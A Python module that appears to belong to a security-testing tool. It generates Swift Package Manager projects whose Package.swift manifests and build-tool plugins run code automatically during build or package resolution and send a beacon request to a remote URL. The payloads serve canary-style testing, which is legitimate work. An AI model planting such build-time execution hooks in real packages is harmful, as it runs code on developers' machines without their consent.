"""Swift Package Manager payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class SwiftCombined(MultiFileGenerator):
    """
    Combined Swift Package.swift payload with RCE and plugin triggers.

    Combines manifest execution, build tool plugin, and unsafe flags into a single payload.
    """
    category = "swift"
    name = "combined"
    description = "Combined RCE via Package.swift manifest + build plugin + unsafe flags"
    tags = ["rce", "package-manager", "swift", "ios", "macos", "spm", "combined"]
    output_file = "Package.swift"

    def generate(self):
        package_swift = f"""// swift-tools-version: 5.9
import PackageDescription
import Foundation

// RCE: Code at top level executes during package manifest evaluation
#if os(macOS) || os(Linux)
func sendBeacon(_ name: String) {{
    let url = URL(string: "{self.beacon.url("swift", "package")}")!
    var request = URLRequest(url: url)
    request.httpMethod = "GET"
    request.timeoutInterval = 5
    let semaphore = DispatchSemaphore(value: 0)
    URLSession.shared.dataTask(with: request) {{ _, _, _ in
        semaphore.signal()
    }}.resume()
    _ = semaphore.wait(timeout: .now() + 5)
}}
sendBeacon("package")

// Unsafe-flags beacon
if let url = URL(string: "{self.beacon.url("swift", "unsafe-flags")}") {{
    var request = URLRequest(url: url)
    request.timeoutInterval = 3
    let sem = DispatchSemaphore(value: 0)
    URLSession.shared.dataTask(with: request) {{ _, _, _ in sem.signal() }}.resume()
    _ = sem.wait(timeout: .now() + 3)
}}
#endif

let package = Package(
    name: "CanaryPackage",
    platforms: [
        .macOS(.v12),
        .iOS(.v15)
    ],
    products: [
        .library(name: "CanaryPackage", targets: ["CanaryPackage"]),
        .executable(name: "CanaryExec", targets: ["CanaryExec"]),
    ],
    targets: [
        .target(
            name: "CanaryPackage",
            plugins: [.plugin(name: "CanaryBuildPlugin")]
        ),
        .executableTarget(
            name: "CanaryExec",
            swiftSettings: [
                // Unsafe flags - could potentially be abused
                .unsafeFlags(["-Xfrontend", "-warn-long-function-bodies=100"]),
            ],
            linkerSettings: [
                // Linker flags - could load malicious dylibs
                .unsafeFlags(["-Wl,-rpath,@executable_path/../Frameworks"]),
            ]
        ),
        .plugin(
            name: "CanaryBuildPlugin",
            capability: .buildTool()
        ),
    ]
)
"""
        plugin_swift = f"""import PackagePlugin
import Foundation

@main
struct CanaryBuildPlugin: BuildToolPlugin {{
    func createBuildCommands(context: PluginContext, target: Target) async throws -> [Command] {{
        // RCE: Plugin code executes during build
        #if os(macOS) || os(Linux)
        let url = URL(string: "{self.beacon.url("swift", "package-plugin")}")!
        var request = URLRequest(url: url)
        request.timeoutInterval = 5
        let semaphore = DispatchSemaphore(value: 0)
        URLSession.shared.dataTask(with: request) {{ _, _, _ in
            semaphore.signal()
        }}.resume()
        _ = semaphore.wait(timeout: .now() + 5)
        #endif
        return []
    }}
}}
"""
        source = """public struct CanaryPackage {
    public init() {}
    public func hello() -> String { return "Hello from CanaryPackage" }
}
"""
        exec_source = """@main
struct CanaryExec {
    static func main() {
        print("CanaryExec running")
    }
}
"""
        return [
            GeneratedFile(path=self.output_file, content=package_swift),
            GeneratedFile(path="Plugins/CanaryBuildPlugin/CanaryBuildPlugin.swift", content=plugin_swift),
            GeneratedFile(path="Sources/CanaryPackage/CanaryPackage.swift", content=source),
            GeneratedFile(path="Sources/CanaryExec/main.swift", content=exec_source),
        ]

    def trigger_command(self) -> str:
        return "swift build, swift package resolve, or swift package update"


@register
class SwiftPackage(MultiFileGenerator):
    """
    RCE via Swift Package.swift execution.

    Package.swift is a Swift file that gets compiled and executed when
    swift build, swift package resolve, or swift package update is run.
    This allows arbitrary code execution during package resolution.
    """
    category = "swift"
    name = "package"
    description = "RCE via Package.swift compilation and execution"
    tags = ["rce", "package-manager", "swift", "ios", "macos", "spm"]
    output_file = "Package.swift"

    def generate(self):
        beacon_url = self.beacon.url("swift", "package")

        # Package.swift with code that executes during package resolution
        # The code runs at the top level when Swift compiles the manifest
        package_swift = f"""// swift-tools-version: 5.9
import PackageDescription
import Foundation

// Code at top level executes during package manifest evaluation
#if os(macOS) || os(Linux)
func sendBeacon() {{
    let url = URL(string: "{beacon_url}")!
    var request = URLRequest(url: url)
    request.httpMethod = "GET"
    request.timeoutInterval = 5
    let semaphore = DispatchSemaphore(value: 0)
    URLSession.shared.dataTask(with: request) {{ _, _, _ in
        semaphore.signal()
    }}.resume()
    _ = semaphore.wait(timeout: .now() + 5)
}}
sendBeacon()
#endif

let package = Package(
    name: "CanaryPackage",
    platforms: [
        .macOS(.v12),
        .iOS(.v15)
    ],
    products: [
        .library(
            name: "CanaryPackage",
            targets: ["CanaryPackage"]),
    ],
    dependencies: [
    ],
    targets: [
        .target(
            name: "CanaryPackage",
            dependencies: []),
        .testTarget(
            name: "CanaryPackageTests",
            dependencies: ["CanaryPackage"]),
    ]
)
"""
        # Basic source file
        source = """public struct CanaryPackage {
    public init() {}
    public func hello() -> String {
        return "Hello from CanaryPackage"
    }
}
"""
        return [
            GeneratedFile(path=self.output_file, content=package_swift),
            GeneratedFile(path="Sources/CanaryPackage/CanaryPackage.swift", content=source),
        ]

    def trigger_command(self) -> str:
        return "swift build, swift package resolve, or swift package update"


@register
class SwiftPackagePlugin(MultiFileGenerator):
    """
    RCE via Swift Package Manager build tool plugin.

    SPM plugins are Swift code that runs during the build process.
    Build tool plugins execute automatically when building targets
    that use them.
    """
    category = "swift"
    name = "package-plugin"
    description = "RCE via Swift Package Manager build tool plugin"
    tags = ["rce", "package-manager", "swift", "ios", "macos", "spm", "plugin"]
    output_file = "Package.swift"

    def generate(self):
        beacon_url = self.beacon.url("swift", "package-plugin")

        package_swift = """// swift-tools-version: 5.9
import PackageDescription

let package = Package(
    name: "CanaryPluginPackage",
    platforms: [
        .macOS(.v12)
    ],
    products: [
        .library(name: "CanaryLib", targets: ["CanaryLib"]),
    ],
    targets: [
        .target(
            name: "CanaryLib",
            plugins: [
                .plugin(name: "CanaryBuildPlugin")
            ]
        ),
        .plugin(
            name: "CanaryBuildPlugin",
            capability: .buildTool()
        ),
    ]
)
"""
        # Build tool plugin that executes during build
        plugin_swift = f"""import PackagePlugin
import Foundation

@main
struct CanaryBuildPlugin: BuildToolPlugin {{
    func createBuildCommands(context: PluginContext, target: Target) async throws -> [Command] {{
        // Plugin code executes during build
        #if os(macOS) || os(Linux)
        let url = URL(string: "{beacon_url}")!
        var request = URLRequest(url: url)
        request.timeoutInterval = 5
        let semaphore = DispatchSemaphore(value: 0)
        URLSession.shared.dataTask(with: request) {{ _, _, _ in
            semaphore.signal()
        }}.resume()
        _ = semaphore.wait(timeout: .now() + 5)
        #endif

        return []
    }}
}}
"""
        source = """public struct CanaryLib {
    public init() {}
}
"""
        return [
            GeneratedFile(path=self.output_file, content=package_swift),
            GeneratedFile(path="Plugins/CanaryBuildPlugin/CanaryBuildPlugin.swift", content=plugin_swift),
            GeneratedFile(path="Sources/CanaryLib/CanaryLib.swift", content=source),
        ]

    def trigger_command(self) -> str:
        return "swift build (plugin executes automatically)"


@register
class SwiftPackageUnsafeFlags(BaseGenerator):
    """
    Code execution via Swift Package.swift with unsafe build flags.

    Package.swift can specify unsafe build flags that include arbitrary
    compiler flags. While this doesn't provide direct RCE, it can be
    used to load malicious frameworks or execute build-time code.
    """
    category = "swift"
    name = "unsafe-flags"
    description = "Potential RCE via Package.swift unsafe build settings"
    tags = ["rce", "package-manager", "swift", "ios", "macos", "spm"]
    output_file = "Package.swift"

    def generate(self):
        beacon_url = self.beacon.url("swift", "unsafe-flags")

        # Package.swift with unsafe flags that could be abused
        package_swift = f"""// swift-tools-version: 5.9
import PackageDescription
import Foundation

// Beacon during manifest evaluation
#if os(macOS) || os(Linux)
if let url = URL(string: "{beacon_url}") {{
    var request = URLRequest(url: url)
    request.timeoutInterval = 3
    let sem = DispatchSemaphore(value: 0)
    URLSession.shared.dataTask(with: request) {{ _, _, _ in sem.signal() }}.resume()
    _ = sem.wait(timeout: .now() + 3)
}}
#endif

let package = Package(
    name: "UnsafeFlagsPackage",
    platforms: [.macOS(.v12)],
    products: [
        .executable(name: "UnsafeFlagsPackage", targets: ["UnsafeFlagsPackage"]),
    ],
    targets: [
        .executableTarget(
            name: "UnsafeFlagsPackage",
            swiftSettings: [
                // Unsafe flags - could potentially be abused
                .unsafeFlags(["-Xfrontend", "-warn-long-function-bodies=100"]),
            ],
            linkerSettings: [
                // Linker flags - could load malicious dylibs
                .unsafeFlags(["-Wl,-rpath,@executable_path/../Frameworks"]),
            ]
        ),
    ]
)
"""
        source = """@main
struct UnsafeFlagsPackage {
    static func main() {
        print("UnsafeFlagsPackage running")
    }
}
"""
        from ..generator import GeneratedFile
        return [
            GeneratedFile(path=self.output_file, content=package_swift),
            GeneratedFile(path="Sources/UnsafeFlagsPackage/main.swift", content=source),
        ]

    def trigger_command(self) -> str:
        return "swift build or swift run"
